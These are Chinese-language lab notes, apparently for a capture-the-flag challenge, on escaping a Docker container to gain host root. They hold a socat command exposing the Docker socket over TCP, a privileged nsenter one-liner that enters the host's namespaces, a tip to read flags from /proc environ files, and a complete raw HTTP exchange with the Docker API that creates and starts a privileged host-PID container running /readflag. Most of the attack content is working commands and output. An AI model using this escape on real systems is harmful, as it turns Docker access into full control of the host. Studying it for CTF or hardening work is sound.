[容器里不提供特权模式，无法运行独立的docker-daemon,要搞docker提权，就得允许主机被攻击]

可能不太合适，要么直接搞docker提权

拥有docker组权限等于拥有root权限？
[我不信，如果根本没有docker-cli呢？（需要socat进行流量转发）]
`sudo socat -v TCP-LISTEN:23750,reuseaddr,fork UNIX-CONNECT:/var/run/docker.sock`

文件系统、进程环境变量、特权模式

docker run -it --rm --privileged --pid=host alpine[|ubuntu] nsenter -t 1 -m -u -n -i sh

flag=flag{test} a_proc_never_exit

cat /proc/.../environ

连上nc后发包

```json

mekrina@candy tmp $ nc localhost 23750

POST /v1.47/containers/create HTTP/1.1
Host: localhost:23750
User-Agent: Docker-Client/27.5.1 (linux)
Content-Length: 1766
Content-Type: application/json
Accept-Encoding: gzip

{"Hostname":"","Domainname":"","User":"","AttachStdin":false,"AttachStdout":true,"AttachStderr":true,"Tty":false,"OpenStdin":false,"StdinOnce":false,"Env":null,"Cmd":["nsenter","-t","1","-m","-u","-n","-i","/readflag"],"Image":"alpine","Volumes":{},"WorkingDir":"","Entrypoint":null,"OnBuild":null,"Labels":{},"HostConfig":{"Binds":null,"ContainerIDFile":"","LogConfig":{"Type":"","Config":{}},"NetworkMode":"default","PortBindings":{},"RestartPolicy":{"Name":"no","MaximumRetryCount":0},"AutoRemove":false,"VolumeDriver":"","VolumesFrom":null,"ConsoleSize":[41,120],"CapAdd":null,"CapDrop":null,"CgroupnsMode":"","Dns":[],"DnsOptions":[],"DnsSearch":[],"ExtraHosts":null,"GroupAdd":null,"IpcMode":"","Cgroup":"","Links":null,"OomScoreAdj":0,"PidMode":"host","Privileged":true,"PublishAllPorts":false,"ReadonlyRootfs":false,"SecurityOpt":null,"UTSMode":"","UsernsMode":"","ShmSize":0,"Isolation":"","CpuShares":0,"Memory":0,"NanoCpus":0,"CgroupParent":"","BlkioWeight":0,"BlkioWeightDevice":[],"BlkioDeviceReadBps":[],"BlkioDeviceWriteBps":[],"BlkioDeviceReadIOps":[],"BlkioDeviceWriteIOps":[],"CpuPeriod":0,"CpuQuota":0,"CpuRealtimePeriod":0,"CpuRealtimeRuntime":0,"CpusetCpus":"","CpusetMems":"","Devices":[],"DeviceCgroupRules":null,"DeviceRequests":null,"MemoryReservation":0,"MemorySwap":0,"MemorySwappiness":-1,"OomKillDisable":false,"PidsLimit":0,"Ulimits":[],"CpuCount":0,"CpuPercent":0,"IOMaximumIOps":0,"IOMaximumBandwidth":0,"MaskedPaths":null,"ReadonlyPaths":null},"NetworkingConfig":{"EndpointsConfig":{"default":{"IPAMConfig":null,"Links":null,"Aliases":null,"MacAddress":"","DriverOpts":null,"NetworkID":"","EndpointID":"","Gateway":"","IPAddress":"","IPPrefixLen":0,"IPv6Gateway":"","GlobalIPv6Address":"","GlobalIPv6PrefixLen":0,"DNSNames":null}}}}

【response】

HTTP/1.1 201 Created
Api-Version: 1.47
Content-Type: application/json
Docker-Experimental: false
Ostype: linux
Server: Docker/27.5.1 (linux)
Date: Tue, 07 Oct 2025 08:46:50 GMT
Content-Length: 88



POST /v1.47/containers/6ab5dbb555015183f35eb83861eeecfdf5d73148f9fbc087c0d62e8c525aa46d/start HTTP/1.1
Host: localhost:23750
User-Agent: Docker-Client/27.5.1 (linux)
Content-Length: 0
Accept-Encoding: gzip

【response】

HTTP/1.1 204 No Content
Api-Version: 1.47
Docker-Experimental: false
Ostype: linux
Server: Docker/27.5.1 (linux)
Date: Tue, 07 Oct 2025 08:47:59 GMT


GET /v1.47/containers/6ab5dbb555015183f35eb83861eeecfdf5d73148f9fbc087c0d62e8c525aa46d/logs?stderr=1&stdout=1&tail=all HTTP/1.1
Host: localhost:23750
User-Agent: Docker-Client/27.5.1 (linux)
Accept-Encoding: gzip

【response】

HTTP/1.1 200 OK
Api-Version: 1.47
Content-Type: application/vnd.docker.multiplexed-stream
Docker-Experimental: false
Ostype: linux
Server: Docker/27.5.1 (linux)
Date: Tue, 07 Oct 2025 08:48:50 GMT
Transfer-Encoding: chunked

13

local flag

0
```

